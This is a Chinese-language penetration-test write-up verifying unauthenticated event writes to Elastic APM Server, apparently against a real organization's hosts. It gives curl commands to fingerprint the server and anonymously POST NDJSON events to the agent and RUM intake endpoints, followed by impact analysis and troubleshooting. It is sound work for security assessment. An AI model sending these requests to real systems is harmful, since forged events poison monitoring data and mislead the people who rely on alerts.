# Elastic APM Server 匿名 intake 未鉴权事件写入（agent + RUM 双接入点，多实例）

## 0. 结论先行

- 类型：**未授权写（unauthorized-access / write-side）**，对应 CVE-2023-31416 同类场景（APM Server ≥8.0 部署时未应用 secret token，匿名 intake 请求被接纳）。
- 成立条件：APM Server 公网可达 + 未启用 secret token / API key。
- 能力上限：**只能写**。不构成 RCE，不能读回已存 APM 数据，不能改配置（`/config/v1/agents` 仍要求合法 `service.name`，只是不做身份校验）。
- 面有两处，必须分别测：agent 侧 `/intake/v2/events` 与 RUM 侧 `/intake/v2/rum/events`（前者开了后者未必开，反之亦然）。
- 一个组织常并存多个 APM 域名（如 `apm.*`、`rdapm.*`），逐实例判定。

## 1. 前置条件

- 能访问目标 APM Server 的 HTTPS（通常 443，可能前置 Cloudflare/nginx）。
- 无需账号、Cookie、token、API key、设备指纹。
- 本机若挂系统 HTTP 代理，先验证代理不会返回伪造页（必要时 `--noproxy '*'`）。

## 2. 三步判定（每步独立可证伪）

### Step 1 — 指纹：确认是 Elastic APM Server 及其版本

```bash
curl -sk -A "Mozilla/5.0" -D - https://<APM_HOST>/
```

预期：

```
HTTP/1.1 200
Content-Type: application/json

{
  "build_date": "2024-01-08T03:12:06+01:00",
  "build_sha": "<40位hex>",
  "publish_ready": true,
  "version": "8.11.4"
}
```

判据：`build_sha` + `publish_ready` + `version` 是 Elastic APM Server 官方根响应字段。
区分：Elasticsearch 9200 回 `you know, for search`；Kibana 回 HTML/kbn-version 头；Fleet Server 根路径不同。

### Step 2 — 鉴权是否被强制：缺参访问 agent 配置接口

```bash
curl -sk -A "Mozilla/5.0" -D - https://<APM_HOST>/config/v1/agents
```

- 未鉴权（漏洞成立）：

```
HTTP/1.1 400
Content-Type: application/json

{
  "error": "service.name is required"
}
```

缺参数时进入**业务参数校验**分支，而不是 401/403 —— 说明请求根本没有经过认证中间件。

- 已加固（此路不通）：

```
HTTP/1.1 401 / 403
{"error":"unauthorized"}  或类似
```

### Step 3 — 未授权写：匿名提交最小 NDJSON 事件（agent 接入点）

```bash
curl -sk -A "Mozilla/5.0" -X POST \
  -H 'Content-Type: application/x-ndjson' \
  --data-binary $'{"metadata":{"service":{"name":"probe","agent":{"name":"probe","version":"1"}}}}\n{"transaction":{"id":"0000000000000001","trace_id":"00000000000000000000000000000001","name":"p","type":"request","duration":1,"span_count":{"started":0}}}' \
  -D - -o /dev/null \
  https://<APM_HOST>/intake/v2/events
```

预期：

```
HTTP/1.1 202
Content-Length: 0
（响应体空）
```

判据：**202 Accepted = intake 成功入队**（APM Server 对受理成功的 intake 请求返回 202，这是业务语义而非"路由存在"）。请求里不含任何 `Authorization` / `Bearer` / `secret_token` / `ApiKey`。

NDJSON 格式要点：
- 第一行必须是 `metadata`（定义 service.name、agent 信息）；
- 之后每行一个事件对象（`transaction` / `error` / `span` / `metricset`）；
- `Content-Type` 必须是 `application/x-ndjson`；
- 行尾用 `\n`，末尾可无换行。

### Step 3b — 未授权写：RUM 接入点（独立开关，常被漏加固）

```bash
curl -sk -A "Mozilla/5.0" -X POST \
  -H 'Content-Type: application/x-ndjson' \
  --data-binary $'{"metadata":{"service":{"name":"probe-rum","agent":{"name":"rum-js","version":"5.0.0"}},"labels":{"probe":"1"}}}' \
  -D - -o /dev/null \
  https://<APM_HOST>/intake/v2/rum/events
```

预期同样是 `HTTP 202`、空响应体。RUM 端点默认面向浏览器、天然无 secret，很多实例只给 agent 端点加了 token，RUM 仍全开；实测本靶标两端口径一致（均 202）。

判定与 Step 3 独立：即使 `/intake/v2/events` 返回 401，也仍要打 RUM 端点；反之亦然。

### Step 4 — 多实例：同组织并存多个 APM 域名（本靶标 apm.* 与 rdapm.*）

对每个疑似实例（`apm.`、`rdapm.`、`apm-*.`、监控子域）跑一遍 Step 1 → Step 3b。同一版本、同一构建（build_sha 相同）很可能同源部署、同样未加固；但结论要按实例各自写证据，不要由一个实例推断另一个。

## 3. 影响面（如实描述）

1. **监控/告警数据投毒**：可伪造任意 `service.name`、事务名、错误信息、标签，触发或淹没告警，误导运维判断。
2. **成本与异常指标伪造**：可写入看似真实的 `metricset` / 错误事件，让平台侧看到虚假异常或虚假正常（资金盘的"异常监控"数据可信度归零）。
3. **索引污染**：向 `traces-apm-*` / `logs-apm.error-*` 等数据流写入垃圾文档，影响检索与容量。
4. **资源消耗**：伪造高基数标签（每个唯一标签值都会新增 mapping 维度）或超大事件，可放大 ES 索引压力（本类风险以 DoS 计，非 RCE）。
5. **不可做**：读回已存数据、改配置、执行代码。

## 4. 排他：确认不是"管理面暴露"

同主机探测 24 条路径，全部 `404` + 36B `{"error":"404 page not found"}`：

```
/actuator/health  /metrics  /debug/pprof/  /api/health
/api/v1/traces    /services /instances     /api/status
/v1/status        /graphql
```

→ 无 pprof / metrics / actuator / 可读 trace 接口。因此定性为**写侧未鉴权**，不要升级表述为"数据可读"或"RCE"。

## 5. 版本侧情报

Elastic APM Server 8.11.4 在本环境可查的 CVE 语料中无可用 RCE：
- CVE-2023-31416 —— 匿名 intake（本条同类，配置类问题，非代码漏洞）
- CVE-2024-11994 / 23448 / 37286 —— 日志泄露类
- CVE-2026-78594 —— 压缩 DoS

## 6. 失败排查

| 现象 | 原因 |
|---|---|
| Step 2 返回 401/403 | 已启用 secret_token 或 API key，放弃 |
| Step 3 返回 401/403 | 同上 |
| Step 3b 返回 401/403 | RUM 也配了 token（较少见），但 Step 3 仍可能成立 |
| Step 3 返回 400 body parse error | NDJSON 格式不符（首行非 metadata / Content-Type 错） |
| 全部路径 404 | 前置反代改写了路径，或目标不是 APM Server |
| 返回 HTML / 短页面 | 本机代理污染，`--noproxy '*'` 重试 |

## 7. 操作红线

只投一条带可识别 service.name 的最小事件作证即可；不要批量灌数据、不要伪造告警名去触发客户值班。两个接入点各投一条即止。